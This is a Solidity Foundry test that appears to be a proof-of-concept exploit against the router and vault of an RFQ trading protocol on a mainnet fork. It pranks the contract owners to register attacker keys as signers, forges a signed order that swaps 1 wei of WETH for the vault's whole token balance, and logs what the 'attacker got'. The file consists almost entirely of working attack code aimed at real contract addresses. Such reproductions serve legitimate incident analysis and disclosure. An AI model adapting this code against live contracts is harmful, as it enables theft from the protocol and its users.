pragma solidity ^0.8.20;
interface Vm{function createSelectFork(string calldata,uint256) external returns(uint256);function envString(string calldata) external returns(string memory);function envOr(string calldata,bytes32) external returns(bytes32);function addr(uint256) external returns(address);function sign(uint256,bytes32) external returns(uint8,bytes32,bytes32);function prank(address) external;function startPrank(address,address) external;function stopPrank() external;function deal(address,uint256) external;function parseBytes(string calldata) external pure returns(bytes memory);function readFile(string calldata) external returns(string memory);}
interface S{function owner() external view returns(address);function setSigner(address,bool) external;}
interface W9{function deposit() external payable;function approve(address,uint256) external returns(bool);function balanceOf(address) external view returns(uint256);}
contract T{
 Vm constant vm=Vm(address(uint160(uint256(keccak256("hevm cheat code")))));
 address constant R=0x4777A6B3A9A889ABfd4C7666Bdd2a7AB633293be;address constant P=0xEF435b99C2108D0309211d0Cc05B70D202C0b5dF;address constant V=0xe3D41d19564922C9952f692C5Dd0563030f5f2EF;
 address constant WE=0xC02aaA39b223FE8D0A0e5C4F27eAD9083C756Cc2;address constant ME=address(0xa77ac);address constant LIVE=0x129b3d9a0A6e4Beab88F5CB1e57995d72a6e24f1;
 event log_named_uint(string,uint256);event log_bytes(bytes);uint256 constant KR=0xA11CE;uint256 constant KP=0xB0B;bytes d;
 address[4] T4=[0xA0b86991c6218b36c1d19D4a2e9Eb0cE3606eB48,0xdAC17F958D2ee523a2206206994597C13D831ec7,0x2260FAC5E5542a773Aa44fBCfeDf7C193bc2C599,WE];
 function setUp() public{vm.createSelectFork(vm.envString("RPC"),26732540);d=vm.parseBytes(vm.readFile("./q.hex"));
  address o=S(R).owner();vm.prank(o);S(R).setSigner(vm.addr(KR),true);o=S(P).owner();vm.prank(o);S(P).setSigner(vm.addr(KP),true);
  vm.deal(ME,1 ether);vm.startPrank(ME,ME);W9(WE).deposit{value:1 gwei}();W9(WE).approve(R,1 gwei);vm.stopPrank();}
 function w(uint256 i,uint256 v) internal{bytes memory b=d;assembly{mstore(add(add(b,36),mul(i,32)),v)}d=b;}
 function sg(uint256 at,uint256 k,bytes32 h) internal{(uint8 v,bytes32 r,bytes32 s)=vm.sign(k,h);bytes memory b=d;assembly{let p:=add(add(b,32),at)mstore(p,r)mstore(add(p,32),s)mstore8(add(p,64),v)}d=b;}
 uint256 poolKey=KP;
 function ph(address s,address t,uint256 a,uint256 x) internal view returns(bytes32){bytes32 ds=keccak256(abi.encode(keccak256("EIP712Domain(string name,string version,uint256 chainId,address verifyingContract)"),keccak256("Native RFQ Pool"),keccak256("1"),uint256(1),P));
  bytes memory e=abi.encode(keccak256("Order(uint256 nonce,address signer,address buyerToken,address sellerToken,uint256 buyerTokenAmount,uint256 sellerTokenAmount,uint256 deadlineTimestamp,uint256 confidenceExtractedValueT,uint256 confidenceExtractedValueN,uint256 confidenceExtractedValueE,uint256 confidenceExtractedValueM,bytes16 quoteId)"),uint256(12345678),s,t,WE,a);
  return keccak256(abi.encodePacked("\x19\x01",ds,keccak256(bytes.concat(e,abi.encode(uint256(1),x,x,uint256(0),uint256(0),uint256(0),bytes32(hex"cdf89d8a65ff4831a09eb005607b479900000000000000000000000000000000"))))));}
 function testTake() public{address t=T4[0];uint256 a=W9(t).balanceOf(V);
  w(1,1);w(4,uint160(vm.addr(KP)));w(5,uint160(ME));w(6,uint160(WE));w(7,uint160(t));w(8,1);w(9,a);w(10,1);w(11,block.timestamp+3600);w(12,12345678);w(13,block.timestamp+3600);w(14,0);w(15,0);w(16,0);
  sg(4+31*32,poolKey,ph(vm.addr(KP),t,a,block.timestamp+3600));sg(4+35*32,KR,vm.envOr("H2",bytes32(uint256(1))));
  emit log_bytes(d);uint256 b0=W9(t).balanceOf(ME);vm.startPrank(ME,ME);(bool ok,)=R.call(d);vm.stopPrank();
  emit log_named_uint("ok",ok?1:0);emit log_named_uint("vault had",a);emit log_named_uint("attacker got",W9(t).balanceOf(ME)-b0);}
}
